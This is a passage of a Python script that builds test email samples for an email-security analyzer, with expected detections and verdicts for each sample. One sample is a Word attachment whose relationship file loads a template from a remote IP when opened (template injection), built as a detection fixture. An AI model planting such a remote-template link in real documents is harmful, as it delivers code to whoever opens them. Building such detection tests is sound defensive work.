        'openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://'
        'schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
        'Target="http://203.0.113.5/templates/t.dotm" TargetMode="External"/></Relationships>'
    )
    docx = _zip(
        [
            ("[Content_Types].xml", content_types.encode()),
            ("word/document.xml", b"<w:document/>"),
            ("word/_rels/settings.xml.rels", settings_rels.encode()),
        ]
    )
    clean = (FIXTURES_DIR / "oletools" / "harmless-clean.docx").read_bytes()
    return Sample(
        "remote_template",
        "A Word document that loads a template from a remote server when opened (template "
        "injection), next to a clean document.",
        _with_attachments(
            _mail_headers("Legal <legal@cheap-mailer.example>", "Contract", "Rt01", 21),
            "Please review the contract.",
            [
                Attachment("Contract.docx", "application/octet-stream", docx),
                Attachment("Terms.docx", "application/octet-stream", clean),
            ],
        ),
        expect=frozenset({"attachment.office.remote_template", "url.ip_host"}),
        forbid=frozenset({"attachment.office.macros", "attachment.type_mismatch"}),
    )


def clean_attachment() -> Sample:
    from PIL import Image

    buf = io.BytesIO()
    Image.new("RGB", (120, 40), (30, 90, 160)).save(buf, "PNG")
    return Sample(
        "clean_attachment",
        "An ordinary document and a logo image: nothing risky.",
        _with_attachments(
            _mail_headers("Northwind <news@northwind-books.example>", "Catalogue", "Ca01", 22),
            "Our new catalogue is attached.",
            [
                Attachment(
                    "Catalogue.docx",
                    "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
                    (FIXTURES_DIR / "oletools" / "harmless-clean.docx").read_bytes(),
                ),
                Attachment("logo.png", "image/png", buf.getvalue(), inline=True, content_id="l@x"),
            ],
        ),
        expect=frozenset(),
        forbid=frozenset(
            {
                "attachment.office.macros",
                "attachment.qr_code",
                "attachment.type_mismatch",
                "attachment.executable",
                "attachment.double_extension",
                "attachment.parse_error",
                "attachment.html",
            }
        ),
        deterministic=False,
    )


# Expected verdict of each sample with the built-in rules.
EXPECTED_VERDICTS = {
    "legit_newsletter": "clean",
    "display_name_spoof": "malicious",
    "bec_reply_to": "suspicious",
    "auth_fail": "malicious",
    "forged_auth_results": "malicious",
    "route_anomalies": "malicious",
    "minimal_headers": "suspicious",
    "hostile_subject": "clean",
    "lookalike_sender": "malicious",
    "homoglyph_sender": "malicious",
    "link_tricks": "malicious",
    "rewritten_links": "malicious",
    "html_tricks": "malicious",
    "own_org_lookalike": "malicious",
    "attachment_executables": "malicious",
    "attachment_disguised": "malicious",
    "html_smuggling": "malicious",
    "archives": "malicious",
    "quishing": "malicious",
    "pdf_tricks": "malicious",
    "office_macros": "malicious",
    "remote_template": "malicious",
    "clean_attachment": "clean",
}


def all_samples() -> list[Sample]:
    return [
        legit_newsletter(),
        display_name_spoof(),
        bec_reply_to(),
        auth_fail(),
        forged_auth_results(),
        route_anomalies(),
        minimal_headers(),
        hostile_subject(),
        lookalike_sender(),
        homoglyph_sender(),
        link_tricks(),
        rewritten_links(),
        html_tricks(),
        own_org_lookalike(),
        attachment_executables(),
        attachment_disguised(),
        html_smuggling(),
        archives(),
        quishing(),
        pdf_tricks(),
        office_macros(),
        remote_template(),
        clean_attachment(),
    ]


def write_samples(directory: Path = SAMPLES_DIR, only_new: bool = False) -> list[Path]:
    """Write every sample. With only_new, keep existing non-deterministic samples as they are."""
    directory.mkdir(parents=True, exist_ok=True)
    written = []
    for sample in all_samples():
        if only_new and not sample.deterministic and (directory / f"{sample.name}.eml").exists():
            continue
        path = directory / f"{sample.name}.eml"
        path.write_bytes(sample.raw)
        written.append(path)
    return written


if __name__ == "__main__":
    for p in write_samples():
        print(p)
